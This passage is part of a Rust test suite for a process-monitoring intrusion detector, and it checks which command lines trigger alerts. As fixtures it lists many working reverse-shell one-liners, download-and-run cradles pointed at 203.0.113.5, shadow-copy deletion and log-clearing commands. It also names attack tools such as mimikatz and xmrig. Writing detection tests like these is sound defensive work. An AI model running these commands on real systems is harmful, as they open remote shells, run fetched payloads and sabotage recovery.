        assert_eq!((name.as_str(), ppid, start), ("my (odd) name", 1, 98765));
    }

    #[test]
    fn new_process_tracking() {
        let cfg = Config::default();
        let mut mon = ProcMon::default();
        let mut procs = vec![p(100, 1, "nc", "/usr/bin/nc", "nc -e /bin/sh 1.2.3.4 9")];
        assert_eq!(mon.scan(&cfg, &mut procs).len(), 1);
        assert!(
            mon.scan(&cfg, &mut procs).is_empty(),
            "already-seen process is not re-evaluated"
        );
    }

    fn named(pid: u32, ppid: u32, name: &str, cmd: &str) -> ProcInfo {
        p(pid, ppid, name, &format!("/usr/bin/{}", name), cmd)
    }
    fn fires(f: &[Finding], rule: &str) -> bool {
        f.iter().any(|f| f.rule == rule)
    }

    #[test]
    fn reverse_shell_forms_are_critical() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("bash", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"),
            ("bash", "/bin/bash -c bash -i >& /dev/udp/203.0.113.5/53 0>&1"),
            ("sh", "sh -c exec 5<>/dev/tcp/203.0.113.5/80; cat <&5 | while read l; do $l 2>&5 >&5; done"),
            ("zsh", "zsh -c zmodload zsh/net/tcp; sh -i <&3 >&3 2>&3 /dev/tcp/203.0.113.5/1"),
            ("nc", "nc -e /bin/sh 203.0.113.5 4444"),
            ("nc", "nc 203.0.113.5 4444 -e /bin/bash"),
            ("nc.traditional", "nc.traditional -c /bin/sh 203.0.113.5 4444"),
            ("ncat", "ncat 203.0.113.5 4444 --exec /bin/bash"),
            ("ncat", "ncat --sh-exec bash 203.0.113.5 4444"),
            ("nc.exe", "nc.exe -e cmd.exe 203.0.113.5 4444"),
            ("sh", "sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.5 4242 >/tmp/f"),
            ("bash", "bash -c mkfifo /tmp/p; /bin/sh 0</tmp/p | telnet 203.0.113.5 23 1>/tmp/p"),
            ("python3", "python3 -c import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.5\",4242));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")"),
            ("python", "python -c import socket,subprocess;s=socket.socket();s.connect(('203.0.113.5',1));subprocess.call(['/bin/sh','-i'],stdin=s.fileno())"),
            ("sh", "sh -c python3 -c 'import socket,os;s=socket.socket();os.dup2(s.fileno(),0);os.execv(\"/bin/sh\",[\"sh\"])'"),
            ("perl", "perl -e use Socket;$i=\"203.0.113.5\";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in(1,inet_aton($i)));open(STDIN,\">&S\");exec(\"/bin/sh -i\");"),
            ("php", "php -r $sock=fsockopen(\"203.0.113.5\",4242);exec(\"/bin/sh -i <&3 >&3 2>&3\");"),
            ("ruby", "ruby -rsocket -e f=TCPSocket.open(\"203.0.113.5\",4242).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)"),
            ("socat", "socat tcp-connect:203.0.113.5:4242 exec:/bin/sh,pty,stderr,setsid,sigint,sane"),
            ("socat", "socat openssl-connect:203.0.113.5:443,verify=0 EXEC:/bin/bash"),
            ("socat", "socat UDP:203.0.113.5:53 SYSTEM:bash"),
            ("powershell.exe", "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('203.0.113.5',4242);$stream = $client.GetStream()\""),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            let rs: Vec<_> = f.iter().filter(|f| f.rule == "proc.reverse_shell").collect();
            assert_eq!(rs.len(), 1, "should flag once: {}", cmd);
            assert_eq!(rs[0].severity, Severity::Critical);
            assert_eq!(rs[0].evidence["pid"], "10");
            assert_eq!(rs[0].evidence["cmdline"], cmd, "raw command line kept as evidence");
        }
    }

    #[test]
    fn netcat_without_exec_is_not_a_reverse_shell() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("nc", "nc -z db.internal 5432"),
            ("nc", "nc -zv -w 2 10.0.0.5 22"),
            ("nc", "nc -l 8080"),
            ("ncat", "ncat -l -k 9000"),
            // -C is "send CRLF" (SMTP testing), not -c "run a program".
            ("nc", "nc -C mail.example.com 25"),
            ("ncat", "ncat -C smtp.example.com 25"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(f.is_empty(), "{} -> {:?}", cmd, rules(&f));
        }
    }

    #[test]
    fn mkfifo_needs_a_network_command_word() {
        let cfg = Config::default();
        // "rsync " contains "nc " but is not netcat.
        let f = evaluate(
            &named(
                10,
                1,
                "sh",
                "sh -c mkfifo /tmp/dump.pipe; rsync -a /srv/ backup:/srv/",
            ),
            &[],
            &cfg,
        );
        assert!(f.is_empty(), "{:?}", rules(&f));
        let f = evaluate(
            &named(
                10,
                1,
                "sh",
                "sh -c mkfifo /tmp/q && /usr/bin/nc 203.0.113.5 9 </tmp/q | sh >/tmp/q",
            ),
            &[],
            &cfg,
        );
        assert!(fires(&f, "proc.reverse_shell"));
        assert!(has_cmd("nc 1.2.3.4 9", "nc"));
        assert!(has_cmd("a|nc 1.2.3.4 9", "nc"));
        assert!(!has_cmd("func x", "nc"));
        assert!(!has_cmd("nc", "nc"), "needs an argument");
    }

    #[test]
    fn socket_words_in_harmless_commands_do_not_fire() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("grep", "grep -rn /dev/tcp/ /etc/profile.d"),
            ("python3", "python3 -m http.server 8000"),
            (
                "python3",
                "python3 manage.py runserver --socket /run/app.sock",
            ),
            ("perl", "perl -MIO::Socket -e print 1"),
            ("socat", "socat TCP-LISTEN:8080,fork TCP:127.0.0.1:80"),
            ("less", "less /var/log/php-fsockopen.log"),
            ("bash", "bash -c </dev/tcp/10.0.0.5/22 && echo open"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(f.is_empty(), "{} -> {:?}", cmd, rules(&f));
        }
    }

    #[test]
    fn web_servers_spawning_shells_are_critical() {
        let cfg = Config::default();
        let sh = named(100, 50, "sh", "sh -c id; uname -a");
        for parent in [
            named(50, 1, "nginx", "nginx: worker process"),
            named(50, 1, "apache2", "/usr/sbin/apache2 -k start"),
            named(50, 1, "httpd", "/usr/sbin/httpd -DFOREGROUND"),
            named(50, 1, "php-fpm7.4", "php-fpm: pool www"),
            named(50, 1, "w3wp.exe", "w3wp.exe -ap DefaultAppPool"),
            named(50, 1, "Tomcat9.exe", "Tomcat9.exe //RS//Tomcat9"),
            named(50, 1, "gunicorn", "gunicorn: worker [app:wsgi]"),
            named(
                50,
                1,
                "java",
                "/usr/bin/java -Dcatalina.base=/var/lib/tomcat9 org.apache.catalina.startup.Bootstrap start",
            ),
            named(
                50,
                1,
                "jsvc",
                "jsvc.exec -user tomcat -cp bootstrap.jar org.apache.catalina.startup.Bootstrap",
            ),
        ] {
            let f = evaluate(&sh, &[&parent], &cfg);
            assert_eq!(rules(&f), vec!["proc.service_shell"], "parent {}", parent.name);
            assert_eq!(f[0].severity, Severity::Critical, "parent {}", parent.name);
            assert_eq!(f[0].evidence["service"], parent.name);
            assert_eq!(f[0].evidence["service_pid"], "50");
        }
    }

    #[test]
    fn plain_java_apps_spawning_shells_are_not_web_servers() {
        let cfg = Config::default();
        let sh = named(100, 50, "sh", "sh -c git rev-parse HEAD");
        let gradle = named(
            50,
            1,
            "java",
            "java -cp gradle.jar org.gradle.launcher.GradleMain build",
        );
        assert!(evaluate(&sh, &[&gradle], &cfg).is_empty());
    }

    #[test]
    fn shell_under_shell_under_service_is_found_two_levels_up() {
        let cfg = Config::default();
        let nginx = named(50, 1, "nginx", "nginx: worker process");
        let sh = named(60, 50, "sh", "sh -c bash");
        let bash = named(70, 60, "bash", "bash");
        let f = evaluate(&bash, &[&sh, &nginx], &cfg);
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].evidence["service"], "nginx");
        // Three levels up is out of reach (keeps long-lived admin shells
        // started from a service restart out of the alerts).
        let bash2 = named(80, 70, "bash", "bash");
        assert!(evaluate(&bash2, &[&bash, &sh, &nginx], &cfg).is_empty());
    }

    #[test]
    fn databases_spawning_shells_are_high() {
        let cfg = Config::default();
        let sh = named(100, 50, "bash", "bash -c id");
        for parent in [
            "mysqld",
            "postgres",
            "redis-server",
            "sqlservr.exe",
            "mongod",
        ] {
            let f = evaluate(&sh, &[&named(50, 1, parent, "")], &cfg);
            assert_eq!(rules(&f), vec!["proc.service_shell"], "{}", parent);
            assert_eq!(f[0].severity, Severity::High, "{}", parent);
        }
    }

    #[test]
    fn normal_admin_activity_is_quiet() {
        let cfg = Config::default();
        let sshd = named(50, 1, "sshd", "sshd: alice@pts/0");
        let cron = named(51, 1, "cron", "/usr/sbin/cron -f");
        let systemd = named(1, 0, "systemd", "/sbin/init");
        let sudo = named(52, 1, "sudo", "sudo -i");
        for (proc_, parent) in [
            (named(100, 50, "bash", "bash -c 'echo hi'"), &sshd),
            (named(101, 51, "sh", "/bin/sh -c run-parts --report /etc/cron.hourly"), &cron),
            (named(102, 51, "sh", "/bin/sh -c test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )"), &cron),
            (named(103, 1, "bash", "/bin/bash /usr/local/bin/backup.sh"), &systemd),
            (named(104, 52, "bash", "-bash"), &sudo),
            (named(105, 50, "curl", "curl -fsSL -o /tmp/install.sh https://example.com/install.sh"), &sshd),
            (named(106, 50, "wget", "wget https://example.com/pkg.tar.gz"), &sshd),
            (named(107, 50, "vssadmin", "vssadmin list shadows"), &sshd),
            (named(108, 50, "certutil", "certutil -hashfile setup.exe SHA256"), &sshd),
        ] {
            let f = evaluate(&proc_, &[parent], &cfg);
            assert!(f.is_empty(), "{} -> {:?}", proc_.cmdline, rules(&f));
        }
    }

    #[test]
    fn lolbins_are_high() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("powershell.exe", "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0A"),
            ("pwsh", "pwsh -EncodedCommand SQBFAFgA"),
            ("powershell", "powershell -c [System.Convert]::FromBase64String('aGk=')"),
            ("powershell.exe", "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')"),
            ("powershell.exe", "powershell -c iex (Invoke-WebRequest http://203.0.113.5/a.ps1 -UseBasicParsing)"),
            ("certutil.exe", "certutil.exe -urlcache -split -f http://203.0.113.5/a.exe a.exe"),
            ("certutil.exe", "certutil -decode payload.b64 payload.exe"),
            ("mshta.exe", "mshta.exe http://203.0.113.5/a.hta"),
            ("mshta.exe", "mshta vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"calc\"\"\")"),
            ("regsvr32.exe", "regsvr32 /s /n /u /i:http://203.0.113.5/file.sct scrobj.dll"),
            ("rundll32.exe", "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \""),
            ("bitsadmin.exe", "bitsadmin /transfer job /download /priority high http://203.0.113.5/a.exe C:\\a.exe"),
            ("bash", "bash -c curl -fsSL http://203.0.113.5/x.sh | bash"),
            ("sh", "sh -c wget -qO- http://203.0.113.5/x|sh"),
            ("sh", "sh -c echo Y3VybCBldmls | base64 -d | sh"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(fires(&f, "proc.lolbin"), "should flag: {} -> {:?}", cmd, rules(&f));
            let lb = f.iter().find(|f| f.rule == "proc.lolbin").unwrap();
            assert_eq!(lb.severity, Severity::High);
        }
    }

    #[test]
    fn lolbin_words_in_other_programs_are_ignored() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("notepad.exe", "notepad.exe certutil -urlcache notes.txt"),
            ("python3", "python3 -c print('curl x | sh')"),
            ("mshta.exe", "mshta.exe C:\\apps\\local.hta"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(!fires(&f, "proc.lolbin"), "{} -> {:?}", cmd, rules(&f));
        }
    }

    #[test]
    fn ransomware_recovery_sabotage_is_critical() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet"),
            ("wmic.exe", "wmic shadowcopy delete /nointeractive"),
            ("wbadmin.exe", "wbadmin delete catalog -quiet"),
            ("bcdedit.exe", "bcdedit /set {default} recoveryenabled No"),
            ("cmd.exe", "cmd.exe /c vssadmin delete shadows /all /quiet & bcdedit /set {default} recoveryenabled no"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            let r = f.iter().find(|f| f.rule == "proc.ransomware_prep");
            assert!(r.is_some(), "should flag: {} -> {:?}", cmd, rules(&f));
            assert_eq!(r.unwrap().severity, Severity::Critical);
        }
        // Listing or resizing shadow storage is routine.
        for cmd in [
            "vssadmin list shadows",
            "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=10%",
            "bcdedit /enum",
        ] {
            assert!(
                evaluate(&named(10, 1, "vssadmin.exe", cmd), &[], &cfg).is_empty(),
                "{}",
                cmd
            );
        }
    }

    #[test]
    fn event_log_clearing() {
        let cfg = Config::default();
        let f = evaluate(
            &named(10, 1, "powershell.exe", "powershell -c wevtutil cl System"),
            &[],
            &cfg,
        );
        assert!(fires(&f, "log.cleared"));
        let f = evaluate(
            &named(10, 1, "wevtutil.exe", "wevtutil qe Security /c:5"),
            &[],
            &cfg,
        );
        assert!(f.is_empty());
    }

    #[cfg(not(windows))]
    #[test]
    fn unix_temp_locations_are_suspicious() {
        let cfg = Config::default();
        for exe in [
            "/tmp/.x/kworker",
            "/var/tmp/update",
            "/dev/shm/.s",
            "/run/shm/x",
            "/private/tmp/payload",
            "/Users/Shared/agent",
        ] {
            let f = evaluate(&p(10, 1, "x", exe, ""), &[], &cfg);
            assert_eq!(rules(&f), vec!["proc.suspicious_path"], "{}", exe);
            assert_eq!(f[0].severity, Severity::High);
            assert_eq!(f[0].evidence["exe"], exe);
        }
        for exe in [
            "/usr/bin/tmpwatch",
            "/home/alice/tmp/build/app",
            "/opt/tmp-tools/bin/x",
        ] {
            assert!(
                evaluate(&p(10, 1, "x", exe, ""), &[], &cfg).is_empty(),
                "{}",
                exe
            );
        }
    }

    #[cfg(windows)]
    #[test]
    fn windows_temp_locations_are_suspicious() {
        let cfg = Config::default();
        let f = evaluate(
            &p(10, 1, "a.exe", r"C:\Users\bob\AppData\Local\Temp\a.exe", ""),
            &[],
            &cfg,
        );
        assert_eq!(f[0].severity, Severity::Medium);
        for exe in [
            r"C:\Users\Public\a.exe",
            r"C:\Windows\Temp\a.exe",
            r"C:\PerfLogs\a.exe",
        ] {
            let f = evaluate(&p(10, 1, "a.exe", exe, ""), &[], &cfg);
            assert_eq!(f[0].severity, Severity::High, "{}", exe);
        }
    }

    #[test]
    fn fileless_and_deleted_binaries() {
        let cfg = Config::default();
        let f = evaluate(&p(10, 1, "x", "/memfd:payload (deleted)", ""), &[], &cfg);
        assert_eq!(rules(&f), vec!["proc.fileless"]);
        // runc re-executes itself from a memfd on purpose.
        assert!(evaluate(
            &p(
                10,
                1,
                "runc",
                "/memfd:runc_cloned:/proc/self/exe (deleted)",
                ""
            ),
            &[],
            &cfg
        )
        .is_empty());
        let f = evaluate(&p(10, 1, "app", "/home/u/app (deleted)", ""), &[], &cfg);
        assert_eq!(rules(&f), vec!["proc.deleted_exe"]);
        for exe in [
            "/usr/lib/x (deleted)",
            "/opt/app/bin/x (deleted)",
            "/snap/core/x (deleted)",
        ] {
            assert!(
                evaluate(&p(10, 1, "x", exe, ""), &[], &cfg).is_empty(),
                "{}",
                exe
            );
        }
    }

    #[test]
    fn attack_tools_by_name_exe_or_command_line() {
        let mut cfg = Config::default();
        // Matched by the executable when the process renamed itself.
        let f = evaluate(
            &p(10, 1, "[kworker/0:1]", "/var/lib/.cache/xmrig", ""),
            &[],
            &cfg,
        );
        assert_eq!(f[0].rule, "proc.attack_tool");
        assert_eq!(f[0].severity, Severity::Critical);
        let f = evaluate(&p(10, 1, "mimikatz.exe", "", ""), &[], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
        // Mining pool URLs give away renamed miners.
        let f = evaluate(
            &named(
                10,
                1,
                "systemd-helper",
                "systemd-helper -o stratum+ssl://pool:443 -u wallet",
            ),
            &[],
            &cfg,
        );
        assert!(fires(&f, "proc.attack_tool"));
        for tool in ["linpeas", "chisel", "sqlmap", "hydra", "crackmapexec"] {
            let f = evaluate(&named(10, 1, tool, ""), &[], &cfg);
            assert_eq!(rules(&f), vec!["proc.attack_tool"], "{}", tool);
            assert_eq!(f[0].severity, Severity::High, "{}", tool);
        }
        // Short names only match exactly.
        assert!(evaluate(&named(10, 1, "nxclient", ""), &[], &cfg).is_empty());
        assert!(evaluate(&named(10, 1, "johnson", ""), &[], &cfg).is_empty());
        // Configured extra bad names are critical.
        cfg.detect.bad_process_names = vec!["EvilTool.exe".into()];
        let f = evaluate(&p(10, 1, "eviltool", "", ""), &[], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
    }

    #[test]
    fn extra_service_names_count_as_web_services() {
        let mut cfg = Config::default();
        let node = named(50, 1, "node", "node /srv/app/server.js");
        let sh = named(100, 50, "sh", "sh -c id");
        assert!(evaluate(&sh, &[&node], &cfg).is_empty());
        cfg.detect.service_names = vec!["node".into()];
        let f = evaluate(&sh, &[&node], &cfg);
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].severity, Severity::Critical);
    }

    #[test]
    fn allowlists_silence_only_the_listed_process() {
        let mut cfg = Config::default();
        cfg.allow.process_names = vec!["Nginx.EXE".into()];
        cfg.allow.process_paths = vec!["/opt/backup/".into()];
        // Allow-listed by path prefix: even a tool name match is ignored.
        assert!(evaluate(
            &p(
                10,
                1,
                "rclone",
                "/opt/backup/bin/rclone",
                "rclone sync | bash"
            ),
            &[],
            &cfg
        )
        .is_empty());
        let near = p(10, 1, "hydra", "/opt/backupx/hydra", "");
        assert!(
            !evaluate(&near, &[], &cfg).is_empty(),
            "prefix must match exactly"
        );
        // Allow-listing nginx does not hide a shell that nginx starts.
        let nginx = named(50, 1, "nginx", "nginx: worker process");
        let sh = named(100, 50, "sh", "sh -c id");
        assert_eq!(
            rules(&evaluate(&sh, &[&nginx], &cfg)),
            vec!["proc.service_shell"]
        );
        // An empty exe never matches a path allow-list entry.
        cfg.allow.process_paths = vec!["".into()];
        assert!(!evaluate(&p(10, 1, "xmrig", "", ""), &[], &cfg).is_empty());
    }

    #[test]
    fn profile_keeps_service_shell_and_drops_heuristics() {
        use crate::config::Profile;
        let mut cfg = Config::default();
        let nginx = named(50, 1, "nginx", "nginx: worker process");
        let sh = p(
            100,
            50,
            "sh",
            "/tmp/sh",
            "sh -c curl http://203.0.113.5/x | sh",
        );
        let all = evaluate(&sh, &[&nginx], &cfg);
        assert!(fires(&all, "proc.service_shell"));
        assert!(fires(&all, "proc.lolbin"));
        let kept: Vec<String> = crate::detect::apply_rule_overrides(&cfg, all.clone())
            .into_iter()
            .map(|f| f.rule)
            .collect();
        assert!(
            kept.contains(&"proc.service_shell".to_string()),
            "{:?}",
            kept
        );
        assert!(!kept.contains(&"proc.lolbin".to_string()), "{:?}", kept);
        cfg.detect.profile = Profile::Extended;
        assert_eq!(
            crate::detect::apply_rule_overrides(&cfg, all.clone()).len(),
            all.len()
        );
    }

    #[test]
    fn stat_parsing_edge_cases() {
        let tail = "S 77 1 1 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 424242 1000000 200";
        // Spaces and a closing parenthesis inside the name.
        let s = format!("31337 (Web Content) {}", tail);
        assert_eq!(parse_stat(&s), Some(("Web Content".into(), 77, 424242)));
        let s = format!("9 (a) b) {}", tail);
        assert_eq!(parse_stat(&s).unwrap().0, "a) b");
        let s = format!("9 () {}", tail);
        assert_eq!(parse_stat(&s).unwrap().0, "");
        // Old kernels / truncated reads without starttime still give ppid.
        assert_eq!(parse_stat("9 (x) S 4 1"), Some(("x".into(), 4, 0)));
        // Malformed input is rejected rather than misparsed.
        assert_eq!(parse_stat(""), None);
        assert_eq!(parse_stat("9 x S 4"), None);
        assert_eq!(parse_stat("9 (x)"), None);
        assert_eq!(parse_stat("9 (x) S"), None);
        assert_eq!(parse_stat("9 (x) S notanumber 1"), None);
        assert_eq!(parse_stat("9 )x( S 4"), None);
    }

    #[test]
    fn scan_skips_the_agent_and_its_children_and_relearns_reused_pids() {
        let cfg = Config::default();
        let me = std::process::id();
        let mut mon = ProcMon::default();
        let bad = |pid, ppid| {
            p(
                pid,
                ppid,
                "nc",
                "/usr/bin/nc",
                "nc -e /bin/sh 203.0.113.5 9",
            )
        };
        // The agent's own helper commands are never evaluated.
        let mut procs = vec![
            p(me, 1, "tripvex-agent", "/usr/bin/tripvex-agent", ""),
            bad(500, me),
        ];
        assert!(mon.scan(&cfg, &mut procs).is_empty());
        // A reverse shell whose ancestry runs through the agent is skipped too.
        let mut procs = vec![
            p(me, 1, "tripvex-agent", "/usr/bin/tripvex-agent", ""),
            p(600, me, "sh", "/bin/sh", "sh"),
            bad(601, 600),
        ];
        assert!(mon.scan(&cfg, &mut procs).is_empty());
        // Same pid with a new start time is a new process.
        let mut procs = vec![bad(700, 1)];
        assert_eq!(mon.scan(&cfg, &mut procs).len(), 1);
        procs[0].start = 2;
        assert_eq!(mon.scan(&cfg, &mut procs).len(), 1);
        assert!(mon.scan(&cfg, &mut procs).is_empty());
    }

    #[test]
    fn scan_walks_the_parent_chain() {
        let cfg = Config::default();
        let mut mon = ProcMon::default();
        let mut procs = vec![
            named(1, 0, "systemd", "/sbin/init"),
            named(50, 1, "apache2", "/usr/sbin/apache2 -k start"),
            named(60, 50, "sh", "sh -c whoami"),
        ];
        let f = mon.scan(&cfg, &mut procs);
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].evidence["service"], "apache2");
        // A process that is its own parent does not loop forever.
        let mut procs = vec![named(70, 70, "sh", "sh")];
        assert!(mon.scan(&cfg, &mut procs).is_empty());
    }
}
